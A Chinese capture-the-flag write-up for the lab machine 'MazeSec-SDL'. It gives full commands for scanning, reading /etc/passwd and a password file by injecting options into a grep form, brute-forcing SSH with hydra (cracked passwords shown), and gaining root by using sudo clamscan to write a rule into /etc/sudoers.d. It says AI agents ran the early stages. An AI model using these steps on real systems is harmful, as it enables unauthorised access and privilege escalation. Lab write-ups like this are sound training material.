---
date: 2026-04-26T12:30:00Z
title : 'MazeSec-SDL'
categories:
  - Target Machine
tags:
  - mazesec
---

*PS: 因为今天比较忙，然后想偷偷懒，让 opencode+MiniMax-M2.7 前期打的，但是后面到 ssh 就打不了了，deepseek-v4-pro没找到关键信息卡住了，略逊一筹*

## 信息收集
```bash
nmap -sV -sC -p- 192.168.1.131
# 发现: 22(SSH), 80(HTTP), OpenSSH 10.0p2, Apache PHP
```

Web枚举  

```bash
gobuster dir -u http://192.168.1.131/ -w /usr/share/wordlists/dirb/common.txt
# 发现: index.php, phpinfo.php
```

```bash
curl http://192.168.1.131/index.php
# 发现: Grep 命令接口 - 存在 LFI
```

```bash
curl -X POST http://192.168.1.131/index.php \
  -d "term=.*&path=/home/password.txt&opts[]=r"

# 读取到 35 个密码候选
```

```bash
curl -X POST http://192.168.1.131/index.php \
  -d "term=.*&path=/etc/passwd&opts[]=r"
  
# 发现用户: sublarge(1000), lingmj(1001), dingtom(1002)
```

```bash
hydra -l sublarge -P passwords.txt 192.168.1.131 ssh
# 成功: sublarge:cRyL0libm1TwYW9nG6o1
# 成功: dingtom:QWRRqfkxvUruKKGgx4uk
```

## 提权
#### To sublarge

```bash
sshpass -p "QWRRqfkxvUruKKGgx4uk" ssh dingtom@192.168.1.131
cat /home/sublarge/user.txt
# flag{user-a12a54e153382522c1bbfd247b667b25}
```

```bash
sudo -l
# 发现: (ALL : ALL) NOPASSWD: /usr/bin/clamscan
```


下面我来接手进行操作  

#### To root

```bash
sublarge@SDL:/tmp$  echo "sublarge ALL=(ALL:ALL) NOPASSWD: ALL" > /tmp/pwn
sublarge@SDL:/tmp$  echo 'rule a {strings: $a="sublarge" condition: $a}' > /tmp/a.yara
sublarge@SDL:/tmp$ sudo /usr/bin/clamscan -d /tmp/a.yara --move=/etc/sudoers.d/ /tmp/pwn
sublarge@SDL:/tmp$ sudo -l 
# 发现: (ALL : ALL) NOPASSWD: ALL
root@SDL:~# id
uid=0(root) gid=0(root) groups=0(root)
root@SDL:~# cat root.txt 
flag{root-589c85a767de61cb1a1efe7ed0397649}
```
